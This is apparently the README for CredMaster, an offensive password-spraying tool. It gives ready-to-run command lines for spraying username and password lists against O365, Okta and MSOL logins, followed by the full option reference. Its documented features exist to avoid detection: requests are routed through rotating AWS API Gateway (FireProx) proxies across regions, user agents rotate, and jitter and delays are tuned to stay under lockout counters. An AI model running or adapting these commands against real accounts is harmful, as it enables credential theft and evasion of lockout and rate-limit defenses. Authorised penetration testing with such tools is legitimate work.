A few prerequisites are required to use CredMaster to the fullest.

* AWS access keys
* Python3
* A supported target

AWS access keys can be acquired from the AWS website, a helpful blog can be found here: https://bond-o.medium.com/aws-pass-through-proxy-84f1f7fa4b4b

#### Example Usage

This will run the o365 module with 5 threads and a 10-20 second jitter. It will attempt 3 passwords every 6 hrs (360 min).

```
python3 credmaster.py --access_key <key> --secret_access_key <key> \
    --plugin o365 \
    -u userfile.txt -p passfile.txt -a useragents.txt -o outputfile \
    -t 5 -j 20 -m 10 -d 360 --passwordsperdelay 3
```

This will run the Okta module with one thread and a 10-30 second jitter. It will attempt one password every one hour (60 min).

```
python3 credmaster.py --access_key <key> --secret_access_key <key> \
    --plugin okta -u userfile.txt -p passfile.txt -a useragents.txt -o outputfile \
    -t 1 -j 30 -m 10 -d 60 --passwordsperdelay 1
```

This will run the MSOL module with a userpass file and config file

```
python3 credmaster.py --config aws.config --plugin msol -f userpass.txt -a useragents.txt
```

#### Utilities

Destroy all FireProx created APIs
```
python3 credmaster.py {access args} --clean
```

List all APIs with ID, name and creation date
```
python3 credmaster.py {access args} --api_list
```

Delete a single API
```
python3 credmaster.py {access args} --api_destroy {api id}
```

#### Help Message

```
optional arguments:
  -h, --help            show this help message and exit
  --plugin PLUGIN       Spray plugin
  -u USERFILE, --userfile USERFILE
                        Username file
  -p PASSWORDFILE, --passwordfile PASSWORDFILE
                        Password file
  -f USERPASSFILE, --userpassfile USERPASSFILE
                        Username-Password file (one-to-one map, colon separated)
  -a USERAGENTFILE, --useragentfile USERAGENTFILE
                        Useragent file
  -o OUTFILE, --outfile OUTFILE
                        Output file to write contents (omit extension)
  -t THREADS, --threads THREADS
                        Thread count (default 1, max 15)
  -j JITTER, --jitter JITTER
                        Jitter delay between requests in seconds (applies per-thread)
  -m JITTER_MIN, --jitter_min JITTER_MIN
                        Minimum jitter time in seconds, defaults to 0
  -d DELAY, --delay DELAY
                        Delay between unique passwords, in minutes
  --passwordsperdelay PASSWORDSPERDELAY
                        Number of passwords to be tested per delay cycle
  --profile_name PROFILE_NAME
                        AWS Profile Name to store/retrieve credentials
  --access_key ACCESS_KEY
                        AWS Access Key
  --secret_access_key SECRET_ACCESS_KEY
                        AWS Secret Access Key
  --session_token SESSION_TOKEN
                        AWS Session Token
  --config CONFIG       Authenticate to AWS using config file aws.config
  --clean               Clean up all fireprox AWS APIs from every region, warning irreversible
  --api_destroy API_DESTROY
                        Destroy single API instance, by API ID
  --api_list            List all fireprox APIs
```

#### Command line option details

* `--threads` - The number of attempts to make at the same time. Each thread is a unique AWS region so there is less overlap. The max number of threads is 15
* `--useragentfile` - A list of user agents to rotate through while password spraying
* `--userpassfile` - A file containing username and password combinations, separated by a colon
* `--plugin` - The module/target you wish to use during your password spraying attempts
* `--jitter` and `--jitter_min` - Upper and lower jitter limits, alters time between login attempts
* `--delay` - Provided with a password list, this option allows you to set the amount of time to wait before attempting the next password in the file. This is helpful for preventing rate-limiting and account lockouts.
* `--passwordsperdelay` - The number of passwords per delay cycle. This is helpful for when the lockout counter is high (10 passwords) and you can spray more than one password per delay.
* `--access_key`, `--secret_access_key`, `--profile_name` and `--session_token` - Parameters for AWS access to create FireProx API proxies for use during spraying.
* `--config` - An easy way to specify a file that you can store your AWS access tokens in. A template can be found in this repo.
* `--clean` - remove all APIs from AWS. If you cancel your operations mid-spray, credmaster may leave API gateways configured. This cleans them up.
* `--api_destroy` - remove a single API by ID
* `--api_list` - list all APIs with information about them
